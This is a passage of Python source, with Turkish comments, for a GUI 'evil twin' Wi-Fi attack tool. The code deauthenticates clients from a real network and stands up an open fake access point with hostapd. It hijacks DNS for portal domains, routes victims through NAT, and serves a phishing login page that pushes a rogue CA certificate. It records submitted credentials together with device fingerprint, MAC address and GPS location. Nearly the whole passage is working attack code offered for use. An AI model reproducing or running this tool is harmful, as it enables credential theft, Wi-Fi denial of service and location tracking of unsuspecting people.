        self.run_cmd(f"sudo airmon-ng stop {mon} 2>/dev/null")
        self.run_cmd("sudo service NetworkManager restart")
        self.log("ℹ Tarama bitti, arayüz yönetim moduna döndürüldü.")

    def _update_scan_table(self, aps):
        for i in self.scan_tree.get_children():
            self.scan_tree.delete(i)
        for ap in aps:
            self.scan_tree.insert("", "end", values=ap)
        self.log(f"✅ {len(aps)} ağ bulundu.")
        self.scan_btn.configure(state="normal")

    # ---------------- Saldırı -----------------
    def start_attack(self):
        vals = {k: e.get().strip() for k, e in self.entries.items()}
        vals["template"] = self._selected_template()
        vals["logo"] = self.logo_entry.get().strip()
        if not vals["iface"] or not vals["ssid"] or not vals["channel"]:
            messagebox.showerror("Hata", "Arayüz, SSID ve Kanal zorunlu!")
            return
        missing = self.check_dependencies()
        if missing:
            messagebox.showerror(
                "Eksik Araçlar",
                "Eksik araçlar:\n" + ", ".join(missing))
            return
        self.running = True
        self.start_btn.configure(state="disabled")
        self.stop_btn.configure(state="normal")
        threading.Thread(target=self._attack_worker, args=(vals,),
                         daemon=True).start()

    def _attack_worker(self, v):
        try:
            self.log("=== SALDIRI BAŞLIYOR ===")
            iface = v["iface"]
            self.monitor_iface = f"{iface}mon"

            # 1) Monitor mode
            self.log("[1/6] Monitor moduna geçiliyor...")
            self.run_cmd("sudo airmon-ng check kill")
            self.run_cmd(f"sudo airmon-ng start {iface}")

            # 2) Deauth (hedefli veya broadcast)
            bssid = v["bssid"] if v["bssid"] else "FF:FF:FF:FF:FF:FF"
            if v["client"]:
                self.log(f"[2/6] Hedefli deauth başlıyor "
                         f"(AP: {bssid} → İstemci: {v['client']})")
            else:
                self.log(f"[2/6] Deauth başlıyor (hedef: {bssid} — tüm ağ)")
            self._start_deauth(bssid, v["client"])

            # 3) Sanal AP arayüzü + hostapd
            self.log("[3/6] Sahte AP kuruluyor...")
            self.run_cmd(f"sudo iw dev {self.monitor_iface} interface add "
                         f"{self.ap_iface} type managed 2>/dev/null")
            hostapd_conf = f"""interface={self.ap_iface}
driver=nl80211
ssid={v['ssid']}
channel={v['channel']}
hw_mode=g
auth_algs=1
wpa=0
"""
            with open("/tmp/hostapd.conf", "w") as f:
                f.write(hostapd_conf)
            self.procs.append(self.run_cmd(
                "sudo hostapd /tmp/hostapd.conf", bg=True))

            # 4) DHCP/DNS — captive + portal domainleri gateway'e, kalanı
            #    gerçek DNS'e (internet paylaşımı için)
            self.log("[4/6] DHCP/DNS (dnsmasq) başlatılıyor...")
            self.run_cmd(f"sudo ip addr add 10.0.0.1/24 dev {self.ap_iface} "
                         f"2>/dev/null")
            self.run_cmd(f"sudo ip link set {self.ap_iface} up")
            dns_lines = [
                f"interface={self.ap_iface}",
                "dhcp-range=10.0.0.10,10.0.0.100,12h",
                "dhcp-option=3,10.0.0.1",
                "dhcp-option=6,10.0.0.1",
                "no-resolv",
                "server=8.8.8.8",
                "server=1.1.1.1",
                "bind-interfaces",
                "log-dhcp",
            ]
            hijack = set(CAPTIVE_DOMAINS) | set(
                portals.PORTAL_DOMAINS.values())
            for d in sorted(hijack):
                dns_lines.append(f"address=/{d}/10.0.0.1")
            with open("/tmp/dnsmasq.conf", "w") as f:
                f.write("\n".join(dns_lines) + "\n")
            self.procs.append(self.run_cmd(
                "sudo dnsmasq -C /tmp/dnsmasq.conf -d", bg=True))

            # 5) İnternet paylaşımı (NAT)
            self._setup_nat(v)

            # 6) Captive portal
            self.log("[6/6] Sahte portal başlatılıyor...")
            threading.Thread(target=self._run_portal,
                             args=(v["template"], v["logo"]),
                             daemon=True).start()

            self.log("✅ Saldırı aktif! İstemciler sahte ağa düşecek.")
            self.root.after(0, lambda: self._set_status(
                "Saldırı aktif — kurban bekleniyor..."))

            while self.running:
                time.sleep(5)

        except Exception as e:
            self.log(f"❌ Hata: {e}")
            self.running = False

    def _setup_nat(self, v):
        """Kurbanlara gerçek internet erişimi verir (iptables NAT)."""
        up = v["uplink"] or default_uplink()
        if not up or up == self.ap_iface:
            self.log("ℹ İnternet arayüzü bulunamadı → NAT devre dışı "
                     "(sadece portal ağı çalışır).")
            return
        ap = self.ap_iface
        self.log(f"🌐 İnternet paylaşımı (NAT) ayarlanıyor: {ap} → {up}")
        self.run_cmd("sudo sysctl -w net.ipv4.ip_forward=1")
        rules = [
            ["iptables", "-t", "nat", "-A", "POSTROUTING", "-o", up,
             "-j", "MASQUERADE"],
            ["iptables", "-A", "FORWARD", "-i", ap, "-o", up, "-j", "ACCEPT"],
            ["iptables", "-A", "FORWARD", "-i", up, "-o", ap,
             "-m", "state", "--state", "RELATED,ESTABLISHED", "-j", "ACCEPT"],
        ]
        for r in rules:
            res = self.run_cmd("sudo " + " ".join(r))
            if res is not None and res.returncode == 0:
                self.nat_rules.append(r)
        if len(self.nat_rules) == 3:
            self.log(f"✅ NAT aktif: bağlanan istemciler gerçek internete de "
                     f"erişebilir ({up}).")
        else:
            self.log("⚠ NAT kurallarının bir kısmı uygulanamadı "
                     "(iptables sorunu).")

    def _start_deauth(self, bssid, client=None):
        deauth_interval = self.entries["deauth"].get().strip() or "10"
        target = f"-c {client}" if client else ""
        cmd = (f"sudo timeout {deauth_interval} aireplay-ng --deauth 0 "
               f"-a {bssid} {target} {self.monitor_iface}")
        self.procs.append(self.run_cmd(cmd, bg=True))

        def _loop():
            while self.running:
                time.sleep(int(deauth_interval))
                if self.running:
                    self.procs.append(self.run_cmd(cmd, bg=True))
        threading.Thread(target=_loop, daemon=True).start()

    # ---------------- Fake Portal -----------------
    def _run_portal(self, template, logo_url=None):
        html = build_portal_html(template, logo_url)
        domain = portals.get_portal_domain(template)
        app = self

        certs = ensure_certs(log=self.log)
        if certs:
            server_crt, server_key, ca_crt = certs
            ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            ssl_ctx.load_cert_chain(server_crt, server_key)
            self.log(f"🌐 Portal: https://{domain}/ (HTTPS aktif)")
            self.log(f"📜 CA sertifikası: {ca_crt}")
        else:
            ssl_ctx = None
            self.log(f"🌐 Portal: http://{domain}/ (HTTP)")

        class PortalHandler(http.server.BaseHTTPRequestHandler):
            def _send(self, code, body, ctype="text/html; charset=utf-8"):
                if isinstance(body, str):
                    body = body.encode("utf-8")
                self.send_response(code)
                self.send_header("Content-type", ctype)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                try:
                    self.wfile.write(body)
                except Exception:
                    pass

            def _json(self, obj):
                self._send(200, json.dumps(obj).encode(),
                           "application/json")

            def do_GET(self):
                client_ip = self.client_address[0]
                ua = self.headers.get("User-Agent", "")
                app._client_seen(client_ip, ua)

                host = (self.headers.get("Host") or "").split(":")[0]
                if self.path == "/cert-setup":
                    self._send(200, portals.cert_guide_html(domain))
                    return
                if self.path == "/ca.crt":
                    if certs:
                        try:
                            with open(certs[2], "rb") as f:
                                data = f.read()
                            self._send(200, data,
                                       "application/x-x509-ca-cert")
                        except Exception:
                            self.send_error(404)
                    else:
                        self.send_error(404)
                    return
                if self.path.startswith("/api/"):
                    self._json({"ok": True})
                    return
                # HTTPS modu: yönlendirme yok
                if ssl_ctx:
                    if host != domain and host not in ("10.0.0.1", "localhost"):
                        self.send_response(302)
                        self.send_header("Location", f"https://{domain}/")
                        self.end_headers()
                        return
                    self._send(200, html)
                    return
                # HTTP modu
                if host not in (domain, "10.0.0.1", "localhost"):
                    self.send_response(302)
                    self.send_header("Location", f"http://{domain}/")
                    self.end_headers()
                    return
                self._send(200, html)

            def do_POST(self):
                client_ip = self.client_address[0]
                length = int(self.headers.get("Content-Length", 0) or 0)
                body = self.rfile.read(length).decode("utf-8",
                                                      errors="replace")
                path = self.path.split("?")[0]

                if path == "/api/fp":
                    try:
                        d = json.loads(body or "{}")
                        app._update_ua(client_ip, d.get("ua", ""))
                    except Exception:
                        pass
                    self._json({"ok": True})
                    return
                if path == "/api/geo":
                    try:
                        d = json.loads(body or "{}")
                        app._save_geo(client_ip, d.get("lat"), d.get("lon"),
                                      d.get("acc"))
                    except Exception:
                        pass
                    self._json({"ok": True})
                    return

                # Login formu
                ua = self.headers.get("User-Agent", "")
                fpinfo = fp.fingerprint(client_ip, ua)
                try:
                    from urllib.parse import parse_qs
                    params = parse_qs(body)
                    pretty = "\n".join(
                        f"  {k}: {v[0]}" for k, v in params.items())
                except Exception:
                    pretty = body
                text = (f"=== YAKALANDI ===\n"
                        f"Cihaz : {fpinfo['device']}\n"
                        f"IP    : {client_ip}\n"
                        f"MAC   : {fpinfo['mac']} ({fpinfo['vendor']})\n"
                        f"Veri  :\n{pretty}\n"
                        f"Zaman : {time.strftime('%Y-%m-%d %H:%M:%S')}\n"
                        + "-" * 40)
                app._save_cred(client_ip, text)
                self._send(200, SUCCESS_HTML.replace("</body>",
                                                     GEO_JS + "</body>"))

            def log_message(self, *a):
                pass

        try:
            if ssl_ctx:
                https_server = http.server.HTTPServer(("0.0.0.0", 443),
                                                      PortalHandler)
                https_server.socket = ssl_ctx.wrap_socket(
                    https_server.socket, server_side=True)
                self.portal_servers.append(https_server)
                threading.Thread(target=https_server.serve_forever,
                                 daemon=True).start()
            http_server = http.server.HTTPServer(("0.0.0.0", 80),
                                                 PortalHandler)
            self.portal_servers.append(http_server)
            http_server.serve_forever()
        except Exception as e:
            self.log(f"❌ Portal hatası (port 80/443 meşgul olabilir): {e}")

    # ---------------- Durdur / Temizlik -----------------
    def _emergency_cleanup(self):
        """Program kapanırken yarım kalan süreçleri temizle."""
        if not self.running:
            return
        try:
            self._kill_all()
        except Exception:
            pass

    def _kill_all(self):
        self.run_cmd("sudo pkill hostapd")
        self.run_cmd("sudo pkill dnsmasq")
        self.run_cmd("sudo pkill -f aireplay-ng")
        for p in self.procs:
            try:
                p.terminate()
            except Exception:
                pass
        self.procs.clear()
        for srv in self.portal_servers:
            try:
                srv.shutdown()
                srv.server_close()
            except Exception:
                pass
        self.portal_servers.clear()
        # NAT kurallarını kaldır
        for r in self.nat_rules:
            rule = list(r)
            idx = rule.index("-A")
            rule[idx] = "-D"
            self.run_cmd("sudo " + " ".join(rule))
        self.nat_rules.clear()
        self.run_cmd(f"sudo ip link set {self.ap_iface} down 2>/dev/null")
        self.run_cmd(f"sudo iw dev {self.ap_iface} del 2>/dev/null")

    def stop_attack(self):
        if not self.running:
            self.log("ℹ Saldırı zaten durmuş.")
            return
        self.running = False
        self.log("Saldırı durduruluyor, temizlik yapılıyor...")
        self._kill_all()
        if self.monitor_iface:
            self.run_cmd(f"sudo airmon-ng stop {self.monitor_iface} "
                         f"2>/dev/null")
        self.run_cmd("sudo service NetworkManager restart")
        self.start_btn.configure(state="normal")
        self.stop_btn.configure(state="disabled")
        self.log("✅ Temizlendi. Arayüz eski haline döndü.")


def main():
    # Ctrl+C ile kapanınca temizlik
    def _sig(*a):
        try:
            if app.running:
                app.stop_attack()
        except Exception:
            pass
        raise SystemExit
    signal.signal(signal.SIGINT, _sig)
    signal.signal(signal.SIGTERM, _sig)

    root = tk.Tk()
    global app
    app = EvilTwinTool(root)
    root.mainloop()


if __name__ == "__main__":
    main()
